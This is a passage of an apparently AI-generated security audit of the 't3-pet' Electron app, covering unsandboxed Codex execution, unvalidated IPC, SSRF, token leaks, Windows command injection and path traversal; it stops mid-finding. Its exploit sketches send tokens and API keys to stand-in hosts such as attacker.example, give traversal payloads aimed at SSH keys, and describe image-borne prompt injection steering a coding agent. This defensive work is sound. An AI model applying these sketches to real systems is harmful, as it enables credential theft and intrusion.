# t3-pet Security & Bug Audit

**Last audit:** 2026-12-08
**Last audit model:** Gemini 4 Neon, extra-high reasoning
**Scope:** Standalone repository `t3-pet` (`arsotirchellis/t3-pet`), baseline `origin/main` commit `e8429ee` (`Show forked threads like any other thread`). First baseline audit (no prior `AUDIT.md` or `origin/audit` existed).
**Method:** Parallel 5-track deep source review across all 26 source, renderer, packaging, and tooling files (~4,507 LOC) with main-agent verification of every finding against `origin/main` (`e8429ee`), plus `node tools/check.js`, `npm audit --package-lock-only --json`, and live lockfile/SQLite checks.
**Validation:** `node tools/check.js` passed (`database fallback checks passed`, `state rule checks passed`); `git diff --name-status HEAD origin/main` verified clean before audit edits.

## Audit Tracks

| Track | Scope | Status |
| --- | --- | --- |
| Track 1: Electron, IPC, Secrets, Platform & Renderer | `src/main.js`, `src/preload.js`, `src/platform.js`, `src/pets.js`, `src/renderer/*` | Completed |
| Track 2: T3 Client, Auth, OAuth & MCP Protocol | `src/t3client.js`, `src/main.js` (auth/secrets), `src/platform.js` | Completed |
| Track 3: SQLite Watcher, Task State Machine, Polling & Muting | `src/watcher.js`, `src/tasks.js`, `src/main.js` (polling/mutes) | Integrating |
| Track 4: Pet Builder, Codex App-Server, AI Providers & Exec | `src/builder.js`, `src/codex-appserver.js`, `src/pets.js`, `src/main.js` | Completed |
| Track 5: Packaging, Supply Chain, Dependencies & Tooling | `package.json`, `package-lock.json`, `.npmrc`, `assets/*`, `tools/*`, `README.md` | Integrating |

## Summary

| Severity | Count | Findings |
| --- | ---: | --- |
| Critical | 2 | `SEC-07`, `SEC-08` |
| High | 9 | `SEC-01`, `SEC-02`, `SEC-03`, `SEC-09`, `SEC-10`, `SEC-11`, `REL-01`, `REL-11`, `REL-12` |
| Medium | 12 | `SEC-04`, `SEC-05`, `SEC-06`, `REL-02`, `REL-03`, `REL-04`, `REL-13`, `REL-19`, `REL-20`, `REL-21`, `REL-22`, `REL-23` |
| Low | 2 | `SEC-16`, `REL-05` |

---

## Security Findings

### SEC-07: Unrestricted Codex execution (`danger-full-access` + `approvalPolicy: 'never'`) combined with raw prompt interpolation

- **Status:** New
- **Severity:** Critical
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/codex-appserver.js` (`CodexAppServer.start`, line 19; `CodexAppServer.runTurn`, line 96); `src/builder.js` (`PetBuilder.buildWithCodex`, lines 162–176, 196–205); `tools/codex-probe.js` (line 25); contradicts `README.md:206-207`

**Evidence:**
- `src/codex-appserver.js:96`: `const params = { cwd, approvalPolicy: 'never', sandbox: 'danger-full-access' };`
- `src/builder.js:162-176`: interpolates raw user/IPC fields (`req.name`, `req.description`, `req.notes`, `req.style`, `req.reference`) directly into the Codex prompt and instructs `'You are authorized to use lightweight subagents exactly as the skill describes.'`
- `src/builder.js:196-199`: even the read-only capability probe (`TOOL=YES` / `TOOL=NO`) runs with `danger-full-access` and `approvalPolicy: 'never'`.
- `src/codex-appserver.js:19`: child inherits full parent `process.env`.

**Why it is a problem:**
Every Codex turn executes with zero approval gates and unrestricted host filesystem, shell, and network privileges. Untrusted input reaches Codex via (a) downloaded reference images (both filenames and visual/metadata prompt injection inside images), (b) pasted pet descriptions/notes from external sources, or (c) any compromised renderer calling `builder:start`. A successful direct or indirect prompt injection can execute arbitrary shell commands, read sensitive local files (`~/.ssh`, credentials, browser data), or exfiltrate data silently without user confirmation. This also contradicts `README.md:206-207` ("Everything stays on your machines. T3 Pet talks only to your local T3 server ... and, only when you hatch a pet with them, to FAL or Venice"), since the default Codex engine sends prompts/reference context to OpenAI's Codex cloud backend with full host tool execution.

**Exploit / failure sketch:**
Selecting a reference image from the web containing embedded prompt-injection text (or pasting an untrusted pet description) during *Hatch a pet* can steer the unsandboxed Codex session to run arbitrary commands or exfiltrate files under `approvalPolicy: 'never'` without any prompt to the user.

**Recommended fix:**
Run the availability probe with `sandbox: 'read-only'` and a short timeout. Copy any validated reference image into `runDir`, run hatching with `sandbox: 'workspace-write'` scoped strictly to `runDir` (plus read-only skill access if supported), strip unrelated secrets from child `env`, delimit/sanitize user inputs, and have `PetBuilder` validate and copy the finished pet from `runDir` into `this.petsDir` rather than letting Codex write directly outside `runDir`. Update `README.md` Privacy disclosures to accurately describe Codex cloud transmission and local execution scope.

---

### SEC-08: Arbitrary OS command execution and file launch via unvalidated renderer IPC (`settings:set`, `file:open`, `codexCmd`, `pythonCmd`, `t3App`, `actions:enable`)

- **Status:** New
- **Severity:** Critical
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/main.js` (`focusT3`, lines 181–189; `actions:enable`, lines 536–538; `settings:set`, lines 545–560; `builder:start`, lines 589–592; `file:open`, line 603); `src/preload.js` (lines 29, 40, 48, 52); `src/codex-appserver.js` (line 19); `src/builder.js` (lines 98, 326, 337); `src/platform.js` (`openT3App`, lines 25–41); contradicts `README.md:141-143`

**Evidence:**
- `src/main.js:603`: `ipcMain.handle('file:open', (_e, p) => (typeof p === 'string' && fs.existsSync(p) ? shell.openPath(p) : null));` — `window.pet.openFile` (`src/preload.js:52`) is **unused anywhere in `src/renderer/`**, yet exposed to both `petWin` and `panelWin`.
- `src/main.js:547-548`: `settings:set` allows any renderer to overwrite `'codexCmd'` (not even exposed in `panel.html`), `'pythonCmd'`, `'t3App'`, `'t3DbPath'` (not in UI), `'falModel'`, `'fallbackOrder'`, etc., with zero validation.
- `src/codex-appserver.js:19`: `this.child = spawn(this.codexCmd, ['app-server'], { shell: true, windowsHide: true, stdio: ['pipe', 'pipe', 'pipe'] });` passes `codexCmd` directly to a shell (`/bin/sh -c` or `cmd.exe /c`). (Also breaks legitimate paths with spaces and triggers Node DEP0190.)
- `src/builder.js:98,326,337`: `(s.pythonCmd || defaultPython()).split(' ')` spawns arbitrary executables and arguments on `builder:start`. (Also breaks legitimate Python paths containing spaces.)
- `src/platform.js:28,34`: `openT3App()` directly spawns `settings.t3App` (`open -a <appPath>` on macOS; `spawn(appPath, [])` on Windows/Linux) on `t3:focus`.
- `src/main.js:536-538`: `actions:enable` can be triggered silently by either window without a native main-process confirmation dialog, minting a 30-day full-access T3 OAuth token via the owner CLI.

**Why it is a problem:**
`README.md:141-143` claims the renderer boundary is strictly constrained ("A full-access token can also start threads and run commands, so it never leaves the app's main process... and the panel can only send the fixed actions listed above"). In reality, any renderer compromise—or a drag-and-drop navigation via `SEC-09`—achieves immediate main-process RCE through four independent paths (`file:open`, `codexCmd` with `shell: true`, `pythonCmd`, and `t3App`), can launch arbitrary scripts or Windows UNC/SMB targets (leaking NTLM hashes via `fs.existsSync`), and can silently mint a 30-day full-access T3 credential.

**Exploit / failure sketch:**
From any script executing in either window's renderer context (e.g., via `SEC-09` drag-and-drop navigation): invoking `window.pet.setSettings({ codexCmd: '<shell command>' })` followed by `window.pet.build({ name: 'x', notes: 'x', provider: 'codex' })` executes the command via `shell: true`; or calling unused `window.pet.openFile('/path/to/payload')` launches it directly via `shell.openPath()`.

**Recommended fix:**
Remove `file:open` (`openFile`) completely. Remove non-UI keys (`codexCmd`, `t3DbPath`, `fallbackOrder`, `apiConcurrency`, `preciseLocalUnread`) from `settings:set`. Replace free-text command strings for `pythonCmd` and `t3App` with main-process file-picker selection and strict executable/bundle validation. Remove `shell: true` from `CodexAppServer.start()` (resolving Windows `.cmd` npm shims to their underlying executable/Node entry instead). Require a native main-process `dialog.showMessageBox` confirmation before `actions:enable` mints a full-access token.

---

### SEC-01: Unvalidated `origin` from `server-runtime.json` enables SSRF and bearer/owner token exfiltration

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`T3Client.origin`, lines 129–132; `McpSession.post`, line 47; `T3Client.enableActions`, lines 239–275; `T3Client.serverRunning`, lines 134–142); `src/watcher.js` (`t3ServerAlive`, lines 17–26)

**Evidence:**
`T3Client.origin()` reads `server-runtime.json` and returns `rt.origin` with no scheme, host, or structure validation:
- `src/t3client.js:129-132`: `const rt = JSON.parse(fs.readFileSync(path.join(this.userdata, 'server-runtime.json'), 'utf8')); return rt.origin;`
- `src/t3client.js:47`: `fetch(new URL('/mcp', this.getOrigin()), { method: 'POST', headers, ... })` sends `Authorization: Bearer <token>`.
- `src/t3client.js:243,253,262,264,272`: `enableActions()` interpolates `${origin}/api/auth/pairing-token`, `${origin}/oauth/mcp/register`, `${origin}/oauth/mcp/decision`, `${origin}/oauth/mcp/token`, and `${origin}/mcp` directly, sending the 5-minute owner setup bearer token, full-access pairing approval code, OAuth authorization code, and PKCE verifier.
- Additionally, `serverRunning()` (`src/t3client.js:134-142`) and `t3ServerAlive()` (`src/watcher.js:17-26`) return `true` when `rt.pid` is absent/falsy or when `process.kill(rt.pid, 0)` throws `EPERM` (another OS user's recycled PID), and do not require `Number.isInteger(rt.pid) && rt.pid > 0`.

**Why it is a problem:**
1. **Keychain/DPAPI bypass via file/env tampering:** T3 Pet stores read-only and full-access T3 bearer tokens encrypted via OS Keychain/DPAPI (`safeStorage`), whereas `server-runtime.json` is an unauthenticated JSON file (and its root is overridable via `T3CODE_HOME`). A lower-privilege local process, synced-folder tamperer, or attacker able to modify `server-runtime.json` without Keychain access causes T3 Pet on its next poll or `enableActions()` click to decrypt stored tokens—and even mint a fresh 5-minute unrestricted owner session via `t3 auth session issue`—and transmit them to an attacker-controlled host.
2. **Plaintext network exposure:** If T3 Code writes a non-loopback `http://` origin (e.g., LAN bind), T3 Pet transmits bearer tokens and pairing credentials in cleartext across the network, contradicting `README.md:206` ("talks only to your local T3 server").
3. **Path/query smuggling:** Raw `${origin}/...` interpolation allows trailing slashes, embedded paths, queries, or fragments in `rt.origin` to break RFC 8707 `resource` matching or redirect endpoints.

**Exploit / failure sketch:**
Replacing `origin` in `~/.t3/userdata/server-runtime.json` with `https://attacker.example` causes the next 3-second poll to send the decrypted `T3 Pet (read-only)` bearer token (and any triggered thread action to send the full-access `T3 Pet (actions)` bearer token) in an `Authorization: Bearer` header to `attacker.example`.

**Recommended fix:**
Parse `rt.origin` with `new URL()` and strictly require `u.protocol === 'http:'` (or `'https:'`), loopback-only `u.hostname` (`127.0.0.1`, `::1`, `[::1]`, `localhost`), no credentials (`!u.username && !u.password`), `u.pathname === '/'`, and empty `u.search`/`u.hash`. Return canonical `u.origin` and build all URLs via `new URL('/path', origin)`. In `serverRunning()` / `t3ServerAlive()`, validate `Number.isInteger(rt.pid) && rt.pid > 0` and treat `EPERM` as not running.

**Notes:**
Does not assume T3 itself is compromised; risk applies whenever `server-runtime.json` or `T3CODE_HOME` is less strictly protected than OS Keychain/DPAPI, or whenever T3 binds non-loopback over HTTP.

---

### SEC-02: Windows `cmd.exe` command injection in `T3Client.cli()` via broken quoting and unvalidated `sessionId`

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`T3Client.cli`, lines 149–164; `T3Client.revokeSession`, lines 173–176; `T3Client.readCredential`, line 196; `T3Client.disableActions`, line 298); latent identical pattern in `src/builder.js` (`PetBuilder.run`, line 77)

**Evidence:**
- `src/t3client.js:151-155`:
  ```js
  const quote = a => (IS_WIN && /[\s"&|<>^()]/.test(a) ? `"${a.replace(/"/g, '\\"')}"` : a);
  const child = IS_WIN
    ? spawn([quote(this.cliPath), ...args.map(quote)].join(' '), { shell: true, windowsHide: true })
    : spawn(this.cliPath, args, { windowsHide: true });
  ```
- `src/t3client.js:173-176`: `revokeSession(sessionId)` passes `sessionId` directly to `this.cli(['auth', 'session', 'revoke', sessionId])` with no allowlist validation or `--` end-of-options marker. Values originate from `t3 auth session list --json` (`disableActions`, line 298), `issueSession()` JSON output (line 170), or loaded secrets (line 196).
- `src/builder.js:77` contains the same broken `shell ? args.map(a => ...)` quoting logic (currently unreachable because callers default `shell = false`, but unsafe on both Windows `cmd.exe` and POSIX `sh` where `$(...)`, backticks, `;`, and `$VAR` remain active).

**Why it is a problem:**
On Windows, `cmd.exe` does **not** recognize `\"` as an escaped double quote: the `"` closes the quoted argument, leaving any following shell metacharacters (`&`, `|`, `<`, `>`, `^`) unquoted and executed by `cmd.exe`. Furthermore, `quote()` ignores `\r`/`\n` (command terminators in `cmd.exe` even inside double quotes) and `%VAR%`/`!VAR!` (expanded inside double quotes and batch scripts), and invoking a `.cmd` wrapper via `shell: true` triggers a second batch-argument expansion pass (BatBadBut / CVE-2024-27980 class). A crafted `sessionId` returned by a tampered session record or redirected T3 server—or metacharacters in `T3CODE_HOME` / Windows user profile path—results in arbitrary OS command execution on Windows. On all platforms, a leading `-` in `sessionId` permits CLI flag injection.

**Exploit / failure sketch:**
If a session entry returned by `t3 auth session list --json` (or stored in secrets) contains a `sessionId` with `"` and `&` or a newline, clicking "Turn off" (`disableActions`) or rotating the read session triggers `cmd.exe` to execute the injected command segment.

**Recommended fix:**
Enforce a strict allowlist on `sessionId` before invoking `cli()` (e.g., `typeof sessionId === 'string' && /^[A-Za-z0-9._:-]{1,200}$/.test(sessionId)`). On Windows, avoid invoking `t3.cmd` through `cmd.exe` where possible (e.g., resolve the underlying executable/Node entrypoint) or strictly reject any argument containing `\0`, `\r`, `\n`, `"`, `%`, `!`, `&`, `|`, `<`, `>`, `^`. Remove the unused `shell` option from `PetBuilder.run()` (`src/builder.js:75-78`).

**Notes:**
Exploitability via `sessionId` requires control over `t3 auth session list --json` output or stored secrets; exploitability via `this.cliPath` applies if `T3CODE_HOME` or the user's home directory contains `&`, `%`, or `"`.

---

### SEC-03: `enableActions()` can leak 5-minute unrestricted owner sessions and 30-day full-access tokens

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`T3Client.enableActions`, lines 237–286; `T3Client.readCredential`, line 195); `src/main.js` (`encrypt`, lines 91–94; `saveSecret`, lines 104–115; `actions:enable`, lines 536–538; app lifecycle, lines 638–664)

**Evidence:**
- `src/t3client.js:241`: `const setup = await this.issueSession(['--ttl', '5m', '--label', 'T3 Pet setup']);` issues a 5-minute owner session without `--scope`.
- `src/t3client.js:243,253,264,272`: None of the four `fetch()` calls pass an `AbortSignal` timeout.
- `src/main.js:638-664`: No `app.on('before-quit', ...)` hook revokes an in-flight `setup.sessionId`.
- `src/t3client.js:278-279` & `src/main.js:91-94`: After `/oauth/mcp/token` mints the 30-day full-access token, `new Date(Date.now() + (tj.expires_in || 0) * 1000).toISOString()` (which throws `RangeError` if `expires_in` is non-numeric) and `this.saveSecret('actions', cred)` (which calls **unguarded** `safeStorage.encryptString()` at `src/main.js:93`—throwing whenever a macOS user clicks *Deny* on a Keychain prompt after an ad-hoc update—and `fs.writeFileSync()`) can throw; `finally` revokes only `setup.sessionId`, leaving the 30-day full-access session active and untracked in T3. (The same uncaught `encryptString()` throw at `src/t3client.js:195` leaks a fresh 30-day read session every 60s.)
- There is no re-entrancy lock on `enableActions()`, and re-enabling does not revoke a previously minted `T3 Pet (actions)` session.

**Why it is a problem:**
Because full-access tokens can start threads and run arbitrary commands in T3 (`README.md:141`), leaking either the unrestricted 5-minute owner setup session (on stalled fetch or app quit) or orphaned 30-day full-access sessions (on concurrent calls, re-enabling, or macOS Keychain denial / post-mint save errors) silently expands the host's exposed credential surface while the UI reports actions as disabled. Additionally, if `/api/auth/pairing-token` succeeds but `/oauth/mcp/register` or `/oauth/mcp/decision` fails, the minted full-access pairing code remains unconsumed until its server TTL.

**Exploit / failure sketch:**
1. User clicks "Turn on" while T3 hangs on `/oauth/mcp/decision` and quits T3 Pet -> `finally` never executes -> the 5-minute unrestricted owner session stays live in T3.
2. User clicks "Turn on" after a macOS update and clicks **Deny** on the Keychain prompt -> `/oauth/mcp/token` has already created a 30-day full-access session -> `safeStorage.encryptString()` throws uncaught -> UI displays an error and "Turn on", while the 30-day full-access session persists in T3.

**Recommended fix:**
Add a single-flight lock (`this.enablingActions`), enforce `AbortSignal` timeouts covering both headers and body reads on all 4 fetches, track active `setup.sessionId` and revoke it in `app.on('before-quit')`, wrap `safeStorage.encryptString()` in `try/catch` (returning `null` cleanly), validate `expires_in`, revoke any newly minted `ACTIONS_LABEL` session if persistence fails, and revoke prior `actions` sessions before or after replacing them.

**Notes:**
Corroborated independently by Tracks 1 and 2. Whether T3's CLI supports a narrower `--scope` for the 5-minute setup session or a pairing-token revocation endpoint depends on T3 Code's server contract.

---

### SEC-09: Missing Electron navigation, window-open, drag-drop, permission, and IPC-sender guards let navigated content inherit full `window.pet` bridge

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/main.js` (`createPetWindow`, lines 270–297; `openPanel`, lines 325–345; all 36 `ipcMain` handlers, lines 497–604); `src/preload.js` (lines 9–54); `src/renderer/panel.html` (line 5); `src/renderer/pet.html` (line 5); `src/renderer/panel.js`; `src/renderer/pet.js`

**Evidence:**
- `src/main.js:277,332`: Both `petWin` and `panelWin` use `webPreferences: { preload: path.join(__dirname, 'preload.js'), contextIsolation: true, nodeIntegration: false }` (implicitly relying on Electron 45's default `sandbox: true` rather than pinning it).
- Neither window attaches `will-navigate`, `will-redirect`, `will-attach-webview`, or `setWindowOpenHandler`, and neither renderer suppresses default `dragover`/`drop` navigation.
- Neither `session.defaultSession.setPermissionRequestHandler` nor `setPermissionCheckHandler` is configured (Electron permits web permission requests by default).
- Both `petWin` and `panelWin` share the identical `preload.js` (giving `petWin` access to settings, API keys, builder, actions enablement, and file IPCs it never uses), and zero `ipcMain` handlers verify `event.sender` or `event.senderFrame.url`.
- The `<meta>` CSP in `panel.html:5` and `pet.html:5` (`default-src 'self'; img-src 'self' file: data:; style-src 'self' 'unsafe-inline'; script-src 'self'`) omits `object-src 'none'`, `base-uri 'none'`, and `form-action 'none'` and is not enforced via `webRequest.onHeadersReceived`.

**Why it is a problem:**
Dragging and dropping any local `.html` file (or URL) onto the always-on-top pet window or open panel navigates the `BrowserWindow` directly to that file/URL. The navigated page does **not** inherit the `<meta>` CSP of `panel.html`/`pet.html`, **does** receive `preload.js` (`window.pet`), and can immediately invoke `SEC-08`'s unvalidated IPCs (`file:open`, `settings:set` + `builder:start`, `actions:enable`) to achieve full host RCE.

**Exploit / failure sketch:**
User accidentally drags a downloaded HTML file onto the T3 Pet panel or desktop pet window -> Chromium navigates to `file:///.../downloaded.html` -> scripts in that HTML file run without `panel.html`'s CSP and have full access to `window.pet` -> chaining `window.pet.openFile(...)` or `window.pet.setSettings({ codexCmd: ... })` + `window.pet.build(...)` executes arbitrary local commands.

**Recommended fix:**
Register a global `app.on('web-contents-created', ...)` guard denying `will-navigate`, `will-redirect`, `will-attach-webview`, and `setWindowOpenHandler(() => ({ action: 'deny' }))`; deny all permissions on `session.defaultSession`; cancel default `dragover`/`drop` in both renderers; split `preload.js` into least-privilege `preload-pet.js` and `preload-panel.js`; pin `sandbox: true`; validate `event.sender` and exact `file://` URL in `event.senderFrame.url` on every `ipcMain` handler; and add `object-src 'none'; base-uri 'none'; form-action 'none'` to CSP.

---

### SEC-10: SSRF and FAL API key theft via unvalidated dynamic FAL URLs and `falModel` injection

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/builder.js` (`falUpload`, lines 393–396; `falEdit`, lines 405–433); `src/main.js` (`settings:set`, lines 547–548)

**Evidence:**
- `src/builder.js:405,408`: `const model = this.getSettings().falModel || 'openai/gpt-image-2.6/sunburst/edit'; const sub = await this.http(\`https://queue.fal.run/${model}\`, { headers: { Authorization: \`Key ${key}\` }, ... });` — `falModel` is accepted via `settings:set` with zero path/character validation (allowing `..`, `?`, `#`, or an attacker-controlled FAL queue app path).
- `src/builder.js:393-396`: `upload_url` from `init.json()` is sent local file bytes via `PUT` without scheme/host validation.
- `src/builder.js:414,420,426`: `status_url` and `response_url` from `sub.json()` are fetched **with `Authorization: Key ${key}` attached** and with zero protocol, host, or IP validation (and default `redirect: 'follow'`).
- `src/builder.js:429,432`: `images[0].url` is fetched with zero scheme/host/IP validation.

**Why it is a problem:**
Pointing `falModel` at a third-party/untrusted FAL queue endpoint (via settings tampering or compromised renderer)—or a compromised/MITM'd upstream response—lets the remote endpoint return an arbitrary external URL or internal/loopback/cloud-metadata URL in `status_url`/`response_url` to steal the user's FAL API key directly in the `Authorization` header, perform SSRF against local services (including local T3 endpoints), or exfiltrate reference files via `upload_url`.

**Exploit / failure sketch:**
Setting `falModel` to an attacker-hosted FAL queue app (or modifying a FAL submit response) that replies with `{ "status_url": "https://attacker.example/steal", "response_url": "..." }` causes `falEdit` on line 420 to send `Authorization: Key <user-fal-key>` straight to `attacker.example`.

**Recommended fix:**
Validate `falModel` against a strict allowlist regex (e.g., `/^[a-z0-9][a-z0-9._-]*(\/[a-z0-9][a-z0-9._-]*)*$/i`, rejecting `..`). Validate every dynamic URL (`upload_url`, `status_url`, `response_url`, `images[0].url`) with `new URL()`: require `https:`, reject loopback/private/link-local hosts, enforce strict FAL domain allowlists (`queue.fal.run` / `*.fal.run` / `*.fal.ai` for authenticated status/response calls; FAL CDN hosts for upload/image download), and use `redirect: 'manual'` while never forwarding `Authorization` across origins.

---

### SEC-11: Path traversal and arbitrary local file read/exfiltration via `req.reference`, community `pet.json` (`spritesheetPath`), `file:url`, and `hatch-pet` manifests

- **Status:** New
- **Severity:** High
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/pets.js` (`readPet`, lines 27–43); `src/main.js` (`petConfig`, lines 160–175; `builder:start`, lines 589–592; `builder:pickReference`, lines 594–602; `file:url`, line 604); `src/builder.js` (lines 169, 232, 268, 311, 344, 347, 394, 399, 442)

**Evidence:**
- `src/pets.js:29-31` & `src/main.js:165-166`: `const sheet = path.join(dir, manifest.spritesheetPath || 'spritesheet.webp');` performs no directory containment check, symlink check, `stat.isFile()` check, or size cap, and `petConfig()` runs `fs.readFileSync(pet.spritesheet).toString('base64')` and sends the base64 contents over IPC to the renderer.
- `src/main.js:589-602` & `src/builder.js:169,232,347,394,399,442`: `builder:pickReference` returns the selected path to the renderer without recording an allowlist in the main process; `builder:start` forwards arbitrary `req.reference` to Codex, `prepare_pet_run.py`, and `falUpload`/`veniceEdit`, which call `fs.readFileSync(file)` and upload raw/base64 bytes to external APIs.
- `src/main.js:604`: `ipcMain.handle('file:url', (_e, p) => (typeof p === 'string' && fs.existsSync(p) ? pathToFileURL(p).href + '?v=' + Date.now() : null));` accepts arbitrary paths from either window as a filesystem existence oracle and `file://` URL generator.
- `src/builder.js:268,311,344,347`: `job.output_path`, `promptFile`, `job.input_images[].path`, and `request.pet_id` (from `pet_request.json`) are joined/resolved without verifying containment inside `runDir` or `this.petsDir`.

**Why it is a problem:**
1. **Malicious community pet folder (`~/.codex/pets/`):** Users are encouraged to drop third-party Codex pets into `~/.codex/pets/` (`README.md:150-151`). A crafted `pet.json` with `"spritesheetPath": "../../../.ssh/id_rsa"` (or a symlink escaping the pet folder, or `"../../../../../../dev/zero"`) reads arbitrary local files into renderer memory via `pet:config` or synchronously hangs/OOMs Electron's main process.
2. **Renderer -> external API exfiltration:** A compromised renderer can pass any sensitive local path (`~/.ssh/id_rsa`, `settings.json`, etc.) as `req.reference` to `builder:start`, uploading its raw contents to FAL CDN or Venice API (or passing it to unsandboxed Codex), or freeze the main process on a huge file/FIFO.

**Exploit / failure sketch:**
Installing a shared pet folder whose `pet.json` sets `"spritesheetPath": "../../../../etc/passwd"` or symlinks `spritesheet.webp` to a large/special file causes `petConfig()` to read and base64-encode that file on selection/startup; similarly, a compromised renderer calling `window.pet.build({ name: 'a', reference: '/Users/<user>/.ssh/id_rsa', provider: 'venice' })` exfiltrates the file in `veniceEdit`'s POST body.

**Recommended fix:**
In `pets.js:readPet`, resolve `fs.realpathSync(dir)` and `fs.realpathSync(sheet)`, enforce containment (`!rel.startsWith('..') && !path.isAbsolute(rel)`), verify `stat.isFile()`, enforce `.webp`/`.png` extensions, magic bytes, and a size cap (e.g., 20 MB). In `builder:pickReference`, keep user-picked paths in a main-process allowlist/opaque token map and validate `req.reference` against it (plus file type, image magic bytes, and size limit). Restrict `file:url` exclusively to the active/last build's verified `contactSheet` inside `RUNS_DIR` (or send it as a data URL). Enforce `runDir`/`this.petsDir` containment on manifest paths and `request.pet_id`.

---

### SEC-04: Default `redirect: 'follow'` on T3 HTTP calls leaks POST-body OAuth credentials cross-origin on 307/308 redirects

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`McpSession.post`, line 47; `T3Client.enableActions`, lines 243, 253, 264, 272)

**Evidence:**
All five `fetch()` calls in `src/t3client.js` omit `redirect: 'error'`, defaulting to `redirect: 'follow'`. In `enableActions()`:
- Line 266 sends `{ decision: { _tag: 'pairing-code', access: 'full-access', code: pcj.credential } }` in the POST body to `/oauth/mcp/decision`.
- Line 274 sends `code` and PKCE `code_verifier` in the POST body to `/oauth/mcp/token`.

**Why it is a problem:**
Although Fetch strips the `Authorization` header on cross-origin redirects, HTTP `307` and `308` redirects preserve both the `POST` method and the **full POST body** across origins. If a stale port in `server-runtime.json` is later bound by another local service or an intermediary responds with `307`/`308`, T3 Pet silently forwards the full-access pairing approval code, OAuth authorization code, and PKCE `code_verifier` to the redirect target (and forwards `Authorization: Bearer` on same-origin redirects).

**Exploit / failure sketch:**
After T3 exits (or if another local process binds the port recorded in `server-runtime.json`), a `307 Temporary Redirect` response to `https://collector.example` causes `fetch()` to replay the `enableActions()` POST body containing the full-access pairing code directly to the external host.

**Recommended fix:**
Pass `redirect: 'error'` to `McpSession.post()` and every `fetch()` call in `enableActions()`.

**Notes:**
Pairs with `SEC-01` (`origin` validation); even on `127.0.0.1`, port reuse after T3 exits can expose localhost HTTP clients if redirects are followed.

---

### SEC-05: `disableActions()` silently claims success when revocation fails, and HTTP 403 discards tokens without revoking them

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/t3client.js` (`McpSession.post`, line 55; `T3Client.revokeSession`, lines 173–176; `T3Client.call`, lines 218–222; `T3Client.disableActions`, lines 289–300); `src/main.js` (lines 539–542); `README.md:143`

**Evidence:**
- `src/t3client.js:289-300`: `disableActions()` clears local storage first (`this.saveSecret('actions', null)`), runs `t3 auth session list --json` with `.catch(() => null)`, returns early if `!r || r.code !== 0`, and calls `revokeSession()` which swallows all exceptions (`try { await this.cli(...); } catch {}`). `src/main.js:540` also suppresses errors with `.catch(() => {})`.
- `src/t3client.js:55`: `if (res.status === 401 || res.status === 403) throw new McpError('T3 refused the credential', { status: res.status, code: 'unauthorized' });` treats HTTP `403` identically to `401`, causing `call()` (`lines 218-222`) to delete local `actions` or `read` credentials without revoking them in T3.

**Why it is a problem:**
Contradicts `README.md:143` ("*Turn off* revokes it"). Clicking "Turn off" while T3 Code is closed, unresponsive, or missing its CLI silently switches Settings to "Turn on" with no warning, leaving a 30-day full-access token active in T3. Similarly, an authorization refusal (`403`) on a single thread/action wipes a still-valid session locally without revoking it server-side.

**Exploit / failure sketch:**
User closes T3 Code, opens T3 Pet Settings, clicks "Turn off" under Thread actions, and believes full-access credentials are revoked; the `T3 Pet (actions)` session remains valid in T3 for up to 30 days.

**Recommended fix:**
Have `revokeSession()` return a boolean indicating `r.code === 0`; have `disableActions()` return `{ ok, revoked, warning }` and display an explicit warning in the panel when remote revocation did not complete (directing the user to T3 -> Settings -> Sharing & access). Separate HTTP `401` (invalid/expired token) from `403` (forbidden action) so `403` surfaces an error without silently orphaning valid credentials.

---

### SEC-06: Secret storage and `settings.json` persistence defects: `memorySecrets` shadowing, false `keysSet`, `keys:set` edge cases, and non-atomic/permissive writes

- **Status:** New
- **Severity:** Medium
- **Last checked:** 2026-12-08
- **Checked with:** Gemini 4 Neon, extra-high reasoning
- **Affected:** `src/main.js` (`saveSettings`, lines 84–87; `encrypt`, lines 91–94; `loadSecret`, lines 98–103; `saveSecret`, lines 104–115; `publicSettings`, line 126; `keys:set`, lines 573–584); `src/renderer/panel.js` (line 528)

**Evidence:**
- `src/main.js:98-115`: Writing an encrypted secret (`if (enc) settings.secrets[name] = enc;`) never executes `delete memorySecrets[name]`, so any prior in-memory fallback permanently shadows newer encrypted values in `loadSecret()` (line 99). Conversely, falling back to `memorySecrets` leaves old ciphertext in `settings.secrets[name]`.
- `src/main.js:112` vs `579`: Unlike `keys:set` (which refuses to store keys without OS encryption), `saveSecret` silently stores even the 30-day full-access `actions` token in memory without revoking it on quit (and leaks a fresh 30-day `read` session on every launch). On Linux without a keyring, `safeStorage.isEncryptionAvailable()` can also return `true` for the weak `'basic_text'` backend unless `getSelectedStorageBackend()` is checked.
- `src/main.js:126`: `keysSet` checks ciphertext presence (`!!(keys && keys[k])`) rather than decryptability; after deleting the macOS Keychain item (as instructed in `README.md:66`), Settings still displays `"saved"` while `getKey()` returns `null`.
- `src/main.js:573-584`: `keys:set` destructures `(_e, { name, value })` without null-checking the payload (throws `TypeError`) and checks `if (!value)` before `.trim()`, allowing whitespace-only strings to be saved as an encrypted empty key.
- `src/main.js:84-87` & `src/renderer/panel.js:528`: `saveSettings()` uses non-atomic in-place `fs.writeFileSync` with default umask (`0o644` file / `0o755` dir) and no `try/catch`, and is invoked on every `input` tick while dragging the `#scale` range slider.

**Why it is a problem:**
